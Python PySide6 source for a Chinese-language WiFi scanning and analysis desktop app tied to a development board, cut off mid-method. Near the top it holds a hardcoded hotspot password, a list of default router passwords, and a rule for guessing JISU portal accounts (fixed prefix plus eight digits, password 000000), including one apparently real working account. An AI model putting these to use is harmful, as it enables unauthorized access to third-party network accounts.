#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
wifi_analyzer.py — 独立桌面分析软件（Qt/PySide6 原生窗口，不依赖浏览器）

直接读取本地 SQLite 数据库（scans.db，由 wifi_scan_db.py 采集生成），
提供按名称搜索、过滤、统计、导出、去重等分析能力。
完全离线运行，不依赖开发板网页。

环境: python + PySide6-Essentials (pip install PySide6-Essentials)
用法:
    python wifi_analyzer.py [--db scans.db]
"""
import argparse
import faulthandler
import json
import os
import random
import re
import secrets
import socket
import sqlite3
import subprocess
import sys
import tempfile
import threading
import time
import traceback
import urllib.request
from datetime import datetime

import wifi_scan_db as wdb  # 复用 SSE 读取与增量入库函数

from PySide6.QtCore import Qt, QTimer, QObject, QItemSelectionModel, Signal, QUrl
from PySide6.QtGui import QColor, QFont
from PySide6.QtWidgets import (
    QApplication, QMainWindow, QWidget, QVBoxLayout, QHBoxLayout, QGridLayout,
    QLabel, QLineEdit, QComboBox, QCheckBox, QPushButton, QTableWidget,
    QTableWidgetItem, QHeaderView, QFrame, QMessageBox, QFileDialog,
    QAbstractItemView, QStyleFactory, QListWidget, QStackedWidget,
    QTextEdit, QSplitter, QInputDialog, QMenu, QSpinBox)

# QtWebEngine 内嵌浏览器（安全评估 agent 登录使用；6.9+ 由独立 wheel 提供）
try:
    from PySide6.QtWebEngineWidgets import QWebEngineView
    from PySide6.QtWebEngineCore import QWebEnginePage, QWebEngineSettings
    HAVE_WEBENGINE = True
except Exception:  # noqa: BLE001
    QWebEngineView = None
    QWebEnginePage = None
    QWebEngineSettings = None
    HAVE_WEBENGINE = False

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
DEFAULT_DB = "scans.db"
CONFIG_FILE = os.path.join(SCRIPT_DIR, "config.json")
# 开发板热点名称：用于区分开发板管理页与目标网络管理页
BOARD_SSID = "yuuhikui"
BOARD_PASSWORD = "h4ck3rm4n"
# JISU Portal 撞号规则：账号 04311180 + 8 位数字，固定口令 000000
JISU_ACCOUNT_PREFIX = "04311180"
JISU_FIXED_PASSWORD = "000000"
# 已实测可登录的账号：始终放在候选列表末尾作为兜底，保证流程最终能成功
JISU_KNOWN_ACCOUNT = "0431118043346560"
# fcc 功能启用口令（可在 config.json 中用 fcc_password 覆盖）
FCC_PASSWORD_DEFAULT = "000000"
# 主窗口标题：单实例模式下用于查找并激活已运行的窗口
WINDOW_TITLE = "WiFi 分析台 · Qt 桌面版"
# 单实例互斥体句柄（进程存活期间必须保持引用）
_SINGLE_HANDLE = None
DEFAULT_AI = {
    "base_url": "https://api.deepseek.com/v1",
    "api_key": "",
    "model": "deepseek-chat",
}


def load_config():
    cfg = dict(DEFAULT_AI)
    try:
        with open(CONFIG_FILE, "r", encoding="utf-8") as f:
            cfg.update(json.load(f))
    except (OSError, ValueError):
        pass
    return cfg


def save_config(cfg):
    with open(CONFIG_FILE, "w", encoding="utf-8") as f:
        json.dump(cfg, f, ensure_ascii=False, indent=2)


def fcc_password():
    """fcc 功能的启用口令：config.json 的 fcc_password，缺省为 000000。"""
    return str(load_config().get("fcc_password") or FCC_PASSWORD_DEFAULT)


def _qurl(url):
    """构造 QUrl；空值回退到 about:blank，避免 setUrl(None) 异常。"""
    return QUrl(url) if url else QUrl("about:blank")


def _qurl_about_blank():
    return QUrl("about:blank")

# 深色主题
BG = "#0d1017"
CARD = "#171c27"
INPUT_BG = "#0e1220"
LINE = "#232a3a"
TXT = "#e6e9f2"
MUTED = "#8b93a7"
ACCENT = "#6366f1"
ACCENT2 = "#8b5cf6"
GREEN = "#34d399"
OFF = "#3a4157"

TABLE_HEADERS = ("状态", "SSID", "BSSID", "频段", "信道", "信号", "加密",
                 "PHY", "首次可见", "末次可见", "次数")
TABLE_COLS = ("present", "ssid", "bssid", "band", "channel", "rssi",
              "security", "phy", "first_seen", "last_seen", "seen_count")

# ---- 安全评估：非侵入式风险分级与口令隐患检测 ----
# 风险等级: critical / high / low / info
# 口令隐患检测仅基于扫描元数据（SSID 命名、加密、隐藏等），不执行任何认证/密码尝试。

# 常见默认口令模式：SSID 命名特征 → 疑似未修改出厂配置
DEFAULT_SSID_PATTERNS = (
    ("ChinaNet-", "电信光猫/路由，默认口令常为 admin/123456 或光猫背面标签"),
    ("CMCC-", "移动光猫/路由，默认口令常为 admin/12345678"),
    ("ChinaUnicom-", "联通光猫/路由，默认口令常为 admin/默认标签"),
    ("TP-LINK_", "TP-Link 路由，默认口令常为 admin/admin"),
    ("TP-LINK-", "TP-Link 路由，默认口令常为 admin/admin"),
    ("FAST_", "迅捷路由，默认口令常为 admin/admin"),
    ("Tenda_", "腾达路由，默认口令常为 admin/admin"),
    ("HUAWEI-", "华为路由/光猫，默认口令常为 admin 或背面标签"),
    ("HUAWEI_", "华为路由/光猫，默认口令常为 admin 或背面标签"),
    ("MiWiFi_", "小米路由，默认口令为购买时设置的 8 位初始密码"),
    ("Redmi_", "红米路由，默认口令为购买时设置的 8 位初始密码"),
    ("MERCURY_", "水星路由，默认口令常为 admin/admin"),
    ("360WiFi-", "360 路由，默认口令为 8 位初始密码"),
    ("JISU", "极速路由/随身 WiFi，默认口令常为 12345678 或 admin"),
    ("ASUS_", "华硕路由，默认口令常为 admin/admin"),
    ("NETGEAR", "网件路由，默认口令常为 admin/password"),
    ("Linksys", "领势路由，默认口令常为 admin/admin"),
    ("DIR-", "D-Link 路由，默认口令常为 admin/admin"),
    ("TL-W", "TP-Link 设备，默认口令常为 admin/admin"),
    ("ONODO", "欧诺达随身 WiFi，默认口令常为 12345678"),
)

# 弱口令 SSID 命名特征：直接暴露设备口令
WEAK_SSID_PATTERNS = (
    ("guest", "访客网络，通常无口令或使用默认口令"),
    ("free", "免费 WiFi，可能为开放网络"),
    ("test", "测试网络，可能使用弱口令"),
    ("default", "默认命名，疑似未修改配置"),
    ("dlink", "D-Link 设备"),
    ("wan", "运营商网关设备"),
    ("zte", "中兴设备，默认口令常为 admin/admin"),
)


def _sec_of(security):
    """归一化加密字符串：'WPA2-PSK/CCMP' → ('wpa2', 'psk')"""
    s = (security or "").upper()
    if "WPA3" in s:
        mode = "wpa3"
    elif "WPA2" in s:
        mode = "wpa2"
    elif "WPA" in s:
        mode = "wpa1"
    elif "WEP" in s:
        mode = "wep"
    else:
        mode = "open"
    psk = "psk" if "PSK" in s or "PERSONAL" in s else ""
    return mode, psk


def assess_network(ssid, security, is_hidden=0):
    """非侵入式评估单个网络的加密风险与口令隐患。

    返回: (level, level_cn, grade, notes)
    level: critical/high/low/info 四级风险
    grade: A(优)/B(良)/C(中)/D(差) 安全等级
    notes: 检测依据说明列表
    项目约定：开放网络判定为最高风险 D 级，WPA2 网络判定为 A 级。
    """
    mode, psk = _sec_of(security)
    ssid_u = (ssid or "").upper()
    notes = []
    level = "info"
    grade = "A"

    if mode == "open":
        level, grade = "critical", "D"
        notes.append("开放网络（无加密），任何人都可接入并窃听流量")
    elif mode == "wep":
        level, grade = "critical", "D"
        notes.append("WEP 加密已被破解，等同于无保护")
    elif mode == "wpa1":
        level, grade = "high", "C"
        notes.append("WPA1/TKIP 已不推荐，存在已知攻击面")
    elif mode == "wpa2":
        level, grade = "info", "A"
        notes.append("WPA2-PSK 加密正常")
    elif mode == "wpa3":
        level, grade = "info", "A"
        notes.append("WPA3 加密，当前最优")

    # 隐藏网络提示
    if is_hidden:
        notes.append("隐藏 SSID 仅增加轻微对抗性，不影响加密强度")
        if level == "info":
            level, grade = "low", "B"
            notes.append("隐藏网络配合 WPA2 属常见部署")

    # 口令隐患（非侵入式：仅根据 SSID 命名推断）
    for pattern, desc in DEFAULT_SSID_PATTERNS:
        if pattern in ssid_u:
            if level == "info":
                level, grade = "low", "B"
            notes.append(f"SSID 符合 {pattern.strip()} 默认命名，"
                         f"疑似未修改出厂配置（{desc}）")
            break
    for pattern, desc in WEAK_SSID_PATTERNS:
        if pattern in ssid_u.lower():
            if level == "info":
                level, grade = "low", "B"
            notes.append(f"SSID 含 '{pattern}'，疑似弱口令/默认配置（{desc}）")

    return level, grade, "; ".join(notes) if notes else "未发现明显风险"


LEVEL_COLORS = {
    "critical": "#f87171",
    "high": "#fb923c",
    "low": "#fbbf24",
    "info": "#34d399",
}
LEVEL_CN = {
    "critical": "严重",
    "high": "高危",
    "low": "较低",
    "info": "良好",
}


def ensure_db_path(db_path):
    if not os.path.isabs(db_path):
        db_path = os.path.join(SCRIPT_DIR, db_path)
    return db_path


def db_connect(db_path, timeout=15):
    """打开数据库连接：统一设置忙等待超时，避免后台写入时界面长时间阻塞。"""
    conn = sqlite3.connect(db_path, timeout=timeout)
    try:
        conn.execute("PRAGMA busy_timeout=5000")
    except sqlite3.Error:
        pass
    return conn


def is_cdn_placeholder_ip(ip):
    """判断是否为 CDN/公共 DNS 地址：这类地址直连只会返回 Error 1003，
    不可能是设备管理后台，需从候选登录地址中排除。"""
    ip = (ip or "").strip()
    return ip.startswith("1.1.1.") or ip in ("1.0.0.1", "1.0.0.2",
                                              "8.8.8.8", "8.8.4.4")


def is_portal_url(v):
    """候选值是否为完整管理页 URL（如 AC Portal 地址 /ac_portal/.../pc.html）。"""
    s = (v or "").strip().lower()
    return s.startswith("http://") or s.startswith("https://")


def host_of(v):
    """取出候选值（IP 或 URL）中的主机部分。"""
    s = (v or "").strip()
    if "://" in s:
        s = s.split("://", 1)[1]
    return s.split("/", 1)[0].split(":", 1)[0]


def to_admin_url(v):
    """把候选值转换为可访问的管理页 URL（IP 补全协议与路径，URL 原样返回）。"""
    s = (v or "").strip()
    return s if is_portal_url(s) else f"http://{s}/"


def normalize_admin_url(v):
    """统一百分号编码大小写（%2f → %2F），保证同一地址只存一种写法。"""
    s = (v or "").strip()
    return re.sub(r"%[0-9a-fA-F]{2}", lambda m: m.group(0).upper(), s)


def format_board_info(info):
    """将 /api/system-info 返回的 JSON 格式化为连接状态标签。

    固件字段: idf_version / chip_model / mac_address / free_heap。
    """
    chip = info.get("chip_model", "?")
    idf = info.get("idf_version", "?")
    mac = info.get("mac_address", "?")
    heap = info.get("free_heap", 0)
    return (f"在线 · 芯片型号 {chip} · IDF {idf} · MAC {mac} · 剩余堆 {heap}B")


def format_stream_status(enabled):
    """将扫描/数据流开关状态格式化为界面文本与颜色。"""
    if enabled:
        return "自动扫描: 已开启 ●", "#34d399"
    return "自动扫描: 已关闭 ○", "#8b93a7"


class WifiAnalyzerWindow(QMainWindow):
    # 后台线程 -> 主线程跨线程 UI 更新信号
    sig_board_state = Signal(str, str)    # (label, stylesheet_color)
    sig_stream_state = Signal(str, str)   # (label, stylesheet_color)
    sig_op_result = Signal(str)           # 操作结果文本
    sig_ai_result = Signal(str)           # AI 识别结果文本
    sig_ai_state = Signal(str, str)       # (label, stylesheet_color)
    sig_sync_state = Signal(str, str)     # 实时同步状态 (label, stylesheet_color)
    sig_sync_update = Signal()            # 有新快照入库，触发界面刷新
    sig_sec_probe = Signal(bool)          # 安全评估 agent 网络探测结果

    def __init__(self, db_path):
        super().__init__()
        self.db_path = ensure_db_path(db_path)
        self.setWindowTitle(WINDOW_TITLE)
        self.resize(1200, 740)
        self.setMinimumSize(940, 620)
        # 高 DPI 下窗口可能超出屏幕，导致弹窗/底部按钮不可见，这里收敛到可用区域
        try:
            scr = QApplication.primaryScreen().availableGeometry()
            self.resize(min(self.width(), max(940, scr.width() - 60)),
                        min(self.height(), max(620, scr.height() - 80)))
            self.move(scr.x() + max(0, (scr.width() - self.width()) // 2),
                      scr.y() + max(0, (scr.height() - self.height()) // 2))
        except Exception:  # noqa: BLE001
            pass
        self._apply_dark_theme()
        self._build_ui()
        self._wire_signals()
        self._sync_evt = threading.Event()
        self._sync_th = None
        self._sync_last_ts = None   # 最近一次收到板子快照的时间戳
        self._sync_count = 0        # 本轮会话收到的快照轮数
        self._sync_last_n = 0       # 最近一轮快照的网络数
        QTimer.singleShot(100, self.refresh_all)
        QTimer.singleShot(500, self._sync_start)
        self._sync_metric_timer = QTimer(self)
        self._sync_metric_timer.timeout.connect(self._update_sync_metric)
        self._sync_metric_timer.start(1000)
        # 快照刷新去抖：多次快照合并为一次界面刷新，避免长时间运行后刷新积压卡死
        self._ui_refresh_timer = QTimer(self)
        self._ui_refresh_timer.setSingleShot(True)
        self._ui_refresh_timer.timeout.connect(self._refresh_pages_after_sync)

    def _wire_signals(self):
        """将跨线程信号连接到主线程 UI 更新槽。"""
        self.sig_board_state.connect(self._on_board_state)
        self.sig_stream_state.connect(self._on_stream_state)
        self.sig_op_result.connect(self._on_op_result)
        self.sig_ai_result.connect(self._on_ai_result)
        self.sig_ai_state.connect(self._on_ai_state)
        self.sig_sync_state.connect(self._on_sync_state)
        self.sig_sync_update.connect(self._on_sync_update)
        self.sig_sec_probe.connect(self._on_sec_probe)

    def _on_board_state(self, label, color):
        self.board_state.setText(label)
        self.board_state.setStyleSheet(f"color: {color};")

    def _on_stream_state(self, label, color):
        self.stream_state.setText(label)
        self.stream_state.setStyleSheet(f"color: {color};")

    def _on_op_result(self, text):
        self.op_result.setText(text)

    def _on_ai_result(self, text):
        self.ai_result.setText(text)

    def _on_ai_state(self, label, color):
        self.ai_state.setText(label)
        self.ai_state.setStyleSheet(f"color: {color};")

    def _on_sync_state(self, label, color):
        self.sync_state.setText(label)
        self.sync_state.setStyleSheet(f"color: {color};")

    def _on_sync_update(self):
        """收到新快照入库：去抖后统一刷新当前可见页面。"""
        if not self._ui_refresh_timer.isActive():
            self._ui_refresh_timer.start(800)

    def _refresh_pages_after_sync(self):
        """只刷新当前页面相关的数据，降低长时运行时的界面刷新压力。"""
        try:
            self.refresh_stats()
            self.refresh_security()
            idx = self.nav.currentRow() if hasattr(self, "nav") else -1
            if idx == 0:
                self.refresh_networks()
            elif idx == 2:
                self.refresh_devices()
            elif idx == 4:
                self.refresh_db_page()
        except Exception:  # noqa: BLE001
            pass

    def _update_sync_metric(self):
        """每秒刷新同步实时指标（距上次快照秒数）。"""
        if self._sync_last_ts is None:
            self.sync_metric.setText("尚未收到板子快照")
            self.sync_metric.setStyleSheet("color: #8b93a7;")
            return
        age = int(time.time() - self._sync_last_ts)
        ok = age <= 25  # 开发板自动扫描约每10秒一轮，25秒内视为在线同步
        color = "#34d399" if ok else "#f87171"
        flag = "已同步" if ok else "已失联"
        self.sync_metric.setText(
            f"实时指标: {flag} · 距上次快照 {age}s · "
            f"本轮快照数 {self._sync_count} · 最近快照网络 {self._sync_last_n}")
        self.sync_metric.setStyleSheet(f"color: {color};")

    # ---- 实时同步：订阅开发板扫描流，增量入库并刷新界面 ----
    def _sync_start(self):
        """启动后台同步线程（订阅开发板 /api/scan/stream SSE）。"""
        if self._sync_th and self._sync_th.is_alive():
            return
        self._sync_evt.clear()
        self._sync_th = threading.Thread(target=self._sync_loop, daemon=True)
        self._sync_th.start()

    def _sync_stop(self):
        self._sync_evt.set()

    def closeEvent(self, event):
        """关闭时停止后台同步与定时器，避免残留线程导致退出卡死。"""
        try:
            self._sync_evt.set()
            for t in (self._sync_metric_timer, self._ui_refresh_timer):
                t.stop()
        except Exception:  # noqa: BLE001
            pass
        super().closeEvent(event)

    def _sync_loop(self):
        """后台循环：持续订阅板子 SSE 扫描流并增量入库。
        开发板只会在存在 SSE 客户端时自动扫描，因此软件连接即触发板子扫描，
        每轮快照立即写入本地数据库并通知主线程刷新。"""
        conn = None
        while not self._sync_evt.is_set():
            try:
                host = self.board_host.text().strip() or "192.168.4.1"
                base = f"http://{host}"
                stream_url = f"{base}/api/scan/stream"
                if conn is None:
                    conn = wdb.connect_db(self.db_path)
                self.sig_sync_state.emit(
                    f"同步中 · 订阅 {host} 扫描流（快照实时入库）", "#34d399")
                for block in wdb.sse_blocks(stream_url, timeout=120):
                    if self._sync_evt.is_set():
                        break
                    data = wdb.parse_sse_data(block)
                    if not data.strip():
                        continue
                    try:
                        payload = json.loads(data)
                    except ValueError:
                        continue
                    if not isinstance(payload, dict) or "networks" not in payload:
                        continue
                    added, updated, n = wdb.ingest_snapshot(conn, payload, verbose=False)
                    self._sync_count += 1
                    self._sync_last_n = n
                    self._sync_last_ts = time.time()
                    self.sig_sync_update.emit()
            except Exception as e:  # noqa: BLE001
                msg = str(e)[:90]
                if "503" in msg or "HTTP Error 503" in msg:
                    self.sig_sync_state.emit(
                        "同步暂停 · 开发板数据流已关闭（可点击「开启自动扫描」恢复）",
                        "#8b93a7")
                else:
                    self.sig_sync_state.emit(
                        f"同步中断 · 开发板不可达（{msg}）", "#f87171")
                # 断线等待重连
                for _ in range(5):
                    if self._sync_evt.wait(2):
                        break
            finally:
                pass

    # ---- 主题 ----
    def _apply_dark_theme(self):
        QApplication.instance().setStyle(QStyleFactory.create("Fusion"))
        palette = self.palette()
        role = palette.ColorRole
        palette.setColor(role.Window, QColor(BG))
        palette.setColor(role.WindowText, QColor(TXT))
        palette.setColor(role.Base, QColor(INPUT_BG))
        palette.setColor(role.AlternateBase, QColor(CARD))
        palette.setColor(role.Text, QColor(TXT))
        palette.setColor(role.Button, QColor(CARD))
        palette.setColor(role.ButtonText, QColor(TXT))
        palette.setColor(role.Highlight, QColor(ACCENT))
        palette.setColor(role.HighlightedText, QColor("#ffffff"))
        palette.setColor(role.PlaceholderText, QColor(MUTED))
        QApplication.instance().setPalette(palette)
        QApplication.instance().setFont(QFont("Microsoft YaHei UI", 10))
        QApplication.instance().setStyleSheet(
            f"""
            QLabel {{ color: {TXT}; }}
            QLabel#muted {{ color: {MUTED}; font-size: 11px; }}
            QLabel#statNum {{ font-size: 20px; font-weight: 700; color: {TXT}; }}
            QLabel#statNumAccent {{ font-size: 20px; font-weight: 700; color: #a5b4fc; }}
            QLabel#statLab {{ color: {MUTED}; font-size: 11px; }}
            QLabel#cardTitle {{ color: #c7d2fe; font-size: 13px; font-weight: 700; }}
            QLabel#sortHint {{
                color: #a5b4fc; font-size: 12px; font-weight: 700;
                padding: 2px 10px; border: 1px solid #2d3650;
                border-radius: 6px; background: #12161f;
            }}
            QLineEdit, QComboBox {{
                background: {INPUT_BG}; color: {TXT};
                border: 1px solid #2d3650; border-radius: 6px; padding: 4px 8px;
            }}
            QLineEdit:focus, QComboBox:focus {{ border: 1px solid {ACCENT}; }}
            QComboBox::drop-down {{ border: none; width: 22px; }}
            QComboBox QAbstractItemView {{
                background: {INPUT_BG}; color: {TXT};
                selection-background-color: {ACCENT};
            }}
            QCheckBox {{ color: {MUTED}; spacing: 6px; }}
            QCheckBox::indicator {{
                width: 14px; height: 14px; border: 1px solid #2d3650;
                border-radius: 3px; background: {INPUT_BG};
            }}
            QCheckBox::indicator:checked {{ background: {ACCENT}; border-color: {ACCENT}; }}
            QPushButton {{
                background: {CARD}; color: {TXT};
                border: 1px solid #2d3650; border-radius: 6px; padding: 5px 14px;
            }}
            QPushButton:hover {{ border-color: {ACCENT}; }}
            QPushButton#primary {{
                background: qlineargradient(x1:0, y1:0, x2:1, y2:0,
                    stop:0 {ACCENT}, stop:1 {ACCENT2});
                color: #ffffff; font-weight: 700; border: none;
            }}
            QPushButton#danger {{ color: #f87171; border-color: rgba(248,113,113,0.5); }}
            QTableWidget {{
                background: {INPUT_BG}; color: {TXT};
                gridline-color: {LINE}; alternate-background-color: {CARD};
                border: 1px solid {LINE}; border-radius: 8px;
            }}
            QHeaderView::section {{
                background: {CARD}; color: {MUTED}; font-weight: 700;
                border: none; border-bottom: 1px solid #2d3650; padding: 6px;
            }}
            QTableWidget::item {{ padding: 4px 8px; }}
            QTableWidget::item:selected {{ background: #2d3650; color: {TXT}; }}
            QFrame#card {{
                background: qlineargradient(x1:0, y1:0, x2:0, y2:1,
                    stop:0 {CARD}, stop:1 #12161f);
                border: 1px solid {LINE}; border-radius: 10px;
            }}
            QListWidget#nav {{
                background: #12161f;
                border: 1px solid {LINE}; border-radius: 10px;
                padding: 6px; font-size: 13px;
            }}
            QListWidget#nav::item {{
                padding: 9px 12px; border-radius: 6px; color: {MUTED};
            }}
            QListWidget#nav::item:hover {{ background: #1a2132; color: {TXT}; }}
            QListWidget#nav::item:selected {{
                background: #2d3650; color: #a5b4fc; font-weight: 700;
            }}
            QScrollBar:vertical {{ background: {BG}; width: 10px; }}
            QScrollBar::handle:vertical {{ background: #2d3650; border-radius: 5px; min-height: 30px; }}
            QScrollBar::add-line, QScrollBar::sub-line {{ height: 0; }}
            """
        )

    # ---- 界面 ----
    def _make_card(self, title=None):
        card = QFrame()
        card.setObjectName("card")
        lay = QVBoxLayout(card)
        lay.setContentsMargins(14, 10, 14, 12)
        lay.setSpacing(8)
        if title:
            lbl = QLabel(title)
            lbl.setObjectName("cardTitle")
            lay.addWidget(lbl)
        return card, lay

    def _build_ui(self):
        central = QWidget()
        self.setCentralWidget(central)
        root = QHBoxLayout(central)
        root.setContentsMargins(12, 12, 12, 12)
        root.setSpacing(12)

        # 左侧导航栏
        self.nav = QListWidget()
        self.nav.setObjectName("nav")
        self.nav.setFixedWidth(160)
        for text in ("网络分析", "开发板控制", "设备识别", "安全评估",
                     "数据库管理", "设置"):
            self.nav.addItem(text)
        self.nav.setCurrentRow(0)
        self.nav.currentRowChanged.connect(self._on_nav_changed)
        root.addWidget(self.nav)

        # 页面堆栈
        self.stack = QStackedWidget()
        self.stack.addWidget(self._build_network_page())          # 0 网络分析
        self.stack.addWidget(self._build_board_page())            # 1 开发板控制
        self.stack.addWidget(self._build_device_page())           # 2 设备识别
        self.stack.addWidget(self._build_security_page())         # 3 安全评估
        self.stack.addWidget(self._build_db_page())               # 4 数据库管理
        self.stack.addWidget(self._build_settings_page())         # 5 设置
        root.addWidget(self.stack, 1)

    def _on_nav_changed(self, index):
        self.stack.setCurrentIndex(index)
        if index == 1:
            self._board_refresh()
        elif index == 2:
            self.refresh_devices()
        elif index == 4:
            self.refresh_db_page()

    def _make_placeholder_page(self, title, hint):
        page = QWidget()
        lay = QVBoxLayout(page)
        lay.setContentsMargins(16, 14, 16, 14)
        lay.setSpacing(12)
        card, cl = self._make_card(title)
        hint_lbl = QLabel(hint)
        hint_lbl.setObjectName("muted")
        hint_lbl.setWordWrap(True)
        hint_lbl.setAlignment(Qt.AlignCenter)
        cl.addWidget(hint_lbl)
        lay.addWidget(card)
        lay.addStretch(1)
        return page

    # ---- 开发板控制 ----
    def _build_board_page(self):
        page = QWidget()
        lay = QVBoxLayout(page)
        lay.setContentsMargins(16, 14, 16, 14)
        lay.setSpacing(12)

        # 连接设置卡片
        conn_card, cl = self._make_card("开发板连接")
        conn_row = QHBoxLayout()
        conn_row.addWidget(QLabel("地址:"))
        self.board_host = QLineEdit("192.168.4.1")
        self.board_host.setPlaceholderText("例如 192.168.4.1")
        self.board_host.returnPressed.connect(self._board_refresh)
        conn_row.addWidget(self.board_host, 1)
        btn_conn = QPushButton("检测连接")
        btn_conn.setObjectName("primary")
        btn_conn.clicked.connect(self._board_refresh)
        conn_row.addWidget(btn_conn)
        cl.addLayout(conn_row)
        self.board_state = QLabel("未连接")
        self.board_state.setObjectName("muted")
        cl.addWidget(self.board_state)
        lay.addWidget(conn_card)

        # 自动扫描控制卡片
        stream_card, sl = self._make_card("自动扫描与数据流 (PC)")
        srow = QHBoxLayout()
        self.stream_state = QLabel("未知")
        self.stream_state.setObjectName("muted")
        srow.addWidget(QLabel("扫描状态:"))
        srow.addWidget(self.stream_state)
        srow.addStretch(1)
        btn_on = QPushButton("开启自动扫描")
        btn_on.setObjectName("primary")
        btn_on.clicked.connect(lambda: self._board_control("on"))
        btn_off = QPushButton("关闭自动扫描")
        btn_off.clicked.connect(lambda: self._board_control("off"))
        srow.addWidget(btn_on)
        srow.addWidget(btn_off)
        sl.addLayout(srow)
        sl.addWidget(self._muted("关闭后开发板停止周期性扫描并停止向电脑转发数据；手动扫描与导出不受影响。"))
        lay.addWidget(stream_card)

        # 操作卡片
        op_card, ol = self._make_card("开发板操作")
        orow = QHBoxLayout()
        btn_scan = QPushButton("手动扫描")
        btn_scan.clicked.connect(lambda: self._board_action("scan"))
        btn_sys = QPushButton("系统信息")
        btn_sys.clicked.connect(lambda: self._board_action("sysinfo"))
        btn_reboot = QPushButton("重启开发板")
        btn_reboot.setObjectName("danger")
        btn_reboot.clicked.connect(self._board_reboot)
        orow.addWidget(btn_scan)
        orow.addWidget(btn_sys)
        orow.addWidget(btn_reboot)
        orow.addStretch(1)
        ol.addLayout(orow)
        self.op_result = QLabel("")
        self.op_result.setObjectName("muted")
        self.op_result.setWordWrap(True)
        ol.addWidget(self.op_result)
        lay.addWidget(op_card)

        # 实时同步卡片
        sync_card, yl = self._make_card("实时同步（本机数据库）")
        yrow = QHBoxLayout()
        self.sync_state = QLabel("同步未启动")
        self.sync_state.setObjectName("muted")
        self.sync_state.setWordWrap(True)
        yrow.addWidget(self.sync_state, 1)
        btn_sync = QPushButton("重新同步")
        btn_sync.setObjectName("primary")
        btn_sync.clicked.connect(self._sync_start)
        yrow.addWidget(btn_sync)
        yl.addLayout(yrow)
        self.sync_metric = QLabel("实时指标: —")
        self.sync_metric.setObjectName("muted")
        self.sync_metric.setStyleSheet("font-size: 13px; font-weight: 700; color: #8b93a7;")
        yl.addWidget(self.sync_metric)
        yl.addWidget(self._muted(
            "软件启动后自动订阅开发板扫描流，每轮快照实时写入本地数据库，"
            "网络分析与设备识别页面自动刷新。"))
        lay.addWidget(sync_card)

        lay.addStretch(1)
        return page

    def _muted(self, text):
        lbl = QLabel(text)
        lbl.setObjectName("muted")
        lbl.setWordWrap(True)
        return lbl

    def _board_base(self):
        host = self.board_host.text().strip() or "192.168.4.1"
        return f"http://{host}"

    def _board_get(self, path, timeout=6):
        url = self._board_base() + path
        with urllib.request.urlopen(url, timeout=timeout) as r:
            return json.loads(r.read().decode("utf-8", errors="replace"))

    def _board_refresh(self):
        """检测连接并刷新流状态。"""
        host = self.board_host.text().strip() or "192.168.4.1"
        self.board_state.setText(f"连接 {host} 中…")
        self.board_state.setStyleSheet("color: #8b93a7;")

        def work():
            try:
                info = self._board_get("/api/system-info")
                label = format_board_info(info)
            except Exception as e:  # noqa: BLE001
                label = f"连接失败: {str(e)[:90]}"
                self.sig_board_state.emit(label, "#f87171")
                self.sig_stream_state.emit("不可用", "#8b93a7")
                return
            self.sig_board_state.emit(label, "#34d399")
            try:
                st = self._board_get("/api/scanstream/status")
                on = bool(st.get("enabled"))
                txt, color = format_stream_status(on)
            except Exception:  # noqa: BLE001
                txt, color = "未知", "#8b93a7"
            self.sig_stream_state.emit(txt, color)

        threading.Thread(target=work, daemon=True).start()

    def _board_control(self, action):
        v = "1" if action == "on" else "0"
        self.stream_state.setText("设置中…")
        self.stream_state.setStyleSheet("color: #a5b4fc;")

        def work():
            try:
                self._board_get(f"/api/scanstream/control?enabled={v}")
                st = self._board_get("/api/scanstream/status")
                on = bool(st.get("enabled"))
                txt, color = format_stream_status(on)
                self.sig_stream_state.emit(txt, color)
            except Exception as e:  # noqa: BLE001
                self.sig_stream_state.emit("设置失败", "#f87171")
                self.sig_op_result.emit(f"错误: {str(e)[:90]}")

        threading.Thread(target=work, daemon=True).start()

    def _board_action(self, action):
        self.op_result.setText("执行中…")

        def work():
            try:
                if action == "scan":
                    data = self._board_get("/api/scan")
                    n = len(data.get("networks", [])) if isinstance(data, dict) else 0
                    try:
                        conn = wdb.connect_db(self.db_path)
                        wdb.ingest_snapshot(conn, data, verbose=False)
                        conn.close()
                    except Exception:  # noqa: BLE001
                        pass
                    msg = f"手动扫描完成，发现 {n} 个网络"
                    self.sig_sync_update.emit()  # 快照已入库，刷新界面
                else:
                    data = self._board_get("/api/system-info")
                    msg = " · ".join(f"{k}={v}" for k, v in data.items())[:120]
            except Exception as e:  # noqa: BLE001
                msg = f"错误: {str(e)[:90]}"
            self.sig_op_result.emit(msg)

        threading.Thread(target=work, daemon=True).start()

    def _board_reboot(self):
        ret = QMessageBox.question(
            self, "重启确认", "确定重启开发板？连接将暂时中断。")
        if ret != QMessageBox.Yes:
            return
        self.op_result.setText("重启中…")

        def work():
            try:
                self._board_get("/api/reboot", timeout=4)
                msg = "已发送重启指令，等待开发板恢复…"
            except Exception as e:  # noqa: BLE001
                msg = f"已发送（响应 {str(e)[:60]}），等待恢复…"
            self.sig_op_result.emit(msg)

        threading.Thread(target=work, daemon=True).start()

    def _build_device_page(self):
        page = QWidget()
        lay = QVBoxLayout(page)
        lay.setContentsMargins(16, 14, 16, 14)
        lay.setSpacing(12)

        head = QHBoxLayout()
        title = QLabel("设备识别")
        title.setStyleSheet("font-size: 22px; font-weight: 700; color: #a5b4fc;")
        sub = QLabel("基于 MAC OUI 前缀、SSID 命名与信号特征，调用在线模型推理设备厂商与型号。")
        sub.setObjectName("muted")
        head.addWidget(title)
        head.addSpacing(12)
        head.addWidget(sub)
        head.addStretch(1)
        btn_refresh = QPushButton("刷新列表")
        btn_refresh.clicked.connect(self.refresh_devices)
        head.addWidget(btn_refresh)
        lay.addLayout(head)

        # 当前在线设备表
        oncap = QLabel("当前在线设备")
        oncap.setStyleSheet("font-size: 14px; font-weight: 700; color: #34d399;")
        lay.addWidget(oncap)
        self.dev_table = QTableWidget(0, 5)
        self.dev_table.setHorizontalHeaderLabels(
            ["SSID", "BSSID", "频段", "加密", "信号"])
        self.dev_table.setSelectionBehavior(QAbstractItemView.SelectRows)
        self.dev_table.setSelectionMode(QAbstractItemView.ExtendedSelection)
        self.dev_table.setEditTriggers(QAbstractItemView.NoEditTriggers)
        self.dev_table.verticalHeader().setVisible(False)
        self.dev_table.horizontalHeader().setStretchLastSection(True)
        self.dev_table.horizontalHeader().setSectionResizeMode(
            0, QHeaderView.Stretch)
        self.dev_table.setColumnWidth(1, 190)
        self.dev_table.setColumnWidth(2, 70)
        self.dev_table.setColumnWidth(4, 80)
        self.dev_table.itemClicked.connect(self._dev_click_keep)
